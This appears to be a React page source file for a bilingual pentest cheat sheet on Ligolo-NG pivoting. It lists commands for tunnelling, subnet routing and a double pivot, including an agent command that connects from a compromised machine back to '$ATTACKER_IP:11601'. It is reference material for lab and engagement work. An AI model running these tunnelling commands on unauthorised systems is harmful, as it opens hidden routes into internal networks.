"use client";

import { T } from "@/components/T";
import { useLanguage } from "@/components/LanguageProvider";
export default function LigoloPage() {
  const { lang } = useLanguage();
  type CommandItem = {
    cmd: string;
    why: string;
  };

  type CommandSection = {
    title: string;
    groupId?: string;
    commands: CommandItem[];
  };

  const sections: CommandSection[] = [
    {
      title: "Setup - Interface",
      groupId: "setup",
      commands: [
        {
          cmd: "sudo ip tuntap add user root mode tun ligolo\nsudo ip link set ligolo up",
          why: lang === "fr" ? "Crée et active l'interface TUN ligolo sur l'attaquant. À faire une seule fois par session." : "Creates and brings up the ligolo TUN interface on the attacker. Only once per session.",
        },
        {
          cmd: "sudo ip link delete ligolo",
          why: lang === "fr" ? "Supprime l'interface en fin de mission (nettoyage)." : "Removes the interface at the end of the engagement (cleanup).",
        },
      ],
    },
    {
      title: "Proxy - Attaquant",
      groupId: "proxy",
      commands: [
        {
          cmd: "./proxy -selfcert",
          why: lang === "fr" ? "Lance le proxy sur 0.0.0.0:11601 avec un certificat autosigné (adapté au lab)." : "Starts the proxy on 0.0.0.0:11601 with a self-signed certificate (fine for a lab).",
        },
      ],
    },
    {
      title: "Agent - Cible",
      groupId: "agent",
      commands: [
        {
          cmd: "./agent --connect $ATTACKER_IP:11601 --ignore-cert --retry",
          why: lang === "fr" ? "Connecte l'agent depuis la machine compromise vers le proxy. --retry maintient la connexion." : "Connects the agent from the compromised machine to the proxy. --retry keeps the connection alive.",
        },
      ],
    },
    {
      title: "Session - Gestion",
      groupId: "session",
      commands: [
        {
          cmd: "ligolo-ng » session",
          why: lang === "fr" ? "Liste les sessions actives en attente de sélection." : "Lists the active sessions waiting to be selected.",
        },
        {
          cmd: "ligolo-ng » 1",
          why: lang === "fr" ? "Sélectionne la session numéro 1." : "Selects session number 1.",
        },
        {
          cmd: "ligolo-ng » ifconfig",
          why: lang === "fr" ? "Affiche les interfaces réseau de la machine compromise, utile pour cartographier les subnets internes." : "Shows the compromised machine's network interfaces, handy for mapping internal subnets.",
        },
        {
          cmd: "ligolo-ng » start",
          why: lang === "fr" ? "Lance le tunnel sur l'interface ligolo. Le trafic routé vers ligolo passe par la cible." : "Starts the tunnel on the ligolo interface. Traffic routed to ligolo goes through the target.",
        },
      ],
    },
    {
      title: "Routing - Subnets",
      groupId: "routing",
      commands: [
        {
          cmd: "sudo ip route add $SUBNET dev ligolo",
          why: lang === "fr" ? "Route un subnet interne via l'interface ligolo pour l'atteindre depuis l'attaquant." : "Routes an internal subnet through the ligolo interface to reach it from the attacker.",
        },
        {
          cmd: "ip route list",
          why: lang === "fr" ? "Vérifie les routes actives pour confirmer que le subnet est bien accessible." : "Checks the active routes to confirm the subnet is reachable.",
        },
        {
          cmd: "sudo ip route del $SUBNET dev ligolo",
          why: lang === "fr" ? "Retire une route quand elle n'est plus nécessaire." : "Removes a route once it's no longer needed.",
        },
      ],
    },
    {
      title: "Double Pivot",
      groupId: "doublepivot",
      commands: [
        {
          cmd: "sudo ip tuntap add user root mode tun ligolo2\nsudo ip link set ligolo2 up",
          why: lang === "fr" ? "Crée une seconde interface TUN pour pivoter depuis une deuxième machine compromise." : "Creates a second TUN interface to pivot from a second compromised machine.",
        },
        {
          cmd: "ligolo-ng » listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601 --tcp",
          why: lang === "fr" ? "Ouvre un listener sur l'agent (machine 1) qui redirige vers le proxy. Permet à l'agent 2 de s'y connecter." : "Opens a listener on the agent (machine 1) that forwards to the proxy. Lets agent 2 connect to it.",
        },
        {
          cmd: "ligolo-ng » tunnel_start --tun ligolo2",
          why: lang === "fr" ? "Lance le tunnel sur l'interface ligolo2 pour la session du second agent." : "Starts the tunnel on the ligolo2 interface for the second agent's session.",
        },
        {
          cmd: "sudo ip route add $SUBNET2 dev ligolo2",
          why: lang === "fr" ? "Route le subnet du troisième segment via ligolo2." : "Routes the third segment's subnet through ligolo2.",
        },
      ],
    },
  ];

  return (
    <div className="mx-auto max-w-3xl px-6 py-10 lg:px-10">
      <header className="mb-8 border-b border-border pb-6">
        <p className="mb-2 text-[11px] font-mono tracking-wide text-primary">
          Pivoting
        </p>
        <h1 className="text-2xl font-semibold tracking-tight text-foreground sm:text-3xl">
          Ligolo-NG
        </h1>
        <p className="mt-3 text-sm leading-7 text-muted-foreground"><T fr={<>
          Tunnel TUN kernel-space, routing de subnets internes et double pivot.
        </>} en={<>Kernel-space TUN tunnel, routing internal subnets and double pivots.</>} /></p>
      </header>

      <section className="space-y-4">
        {sections.map((section) => (
          <article key={section.title} id={section.groupId} className="rounded-sm border border-border p-5">
            <h2 className="font-mono text-xs tracking-wide text-primary">{section.title}</h2>
            <div className="mt-3 space-y-4">
              {section.commands.map((item) => (
                <article key={item.cmd} className="rounded-sm border border-border/60 p-3">
                  <pre className="overflow-x-auto rounded-sm bg-muted/30 p-3 text-xs text-foreground">
                    <code>{item.cmd}</code>
                  </pre>
                  <p className="mt-2 text-xs text-muted-foreground">{item.why}</p>
                </article>
              ))}
            </div>
          </article>
        ))}
      </section>
    </div>
  );
}
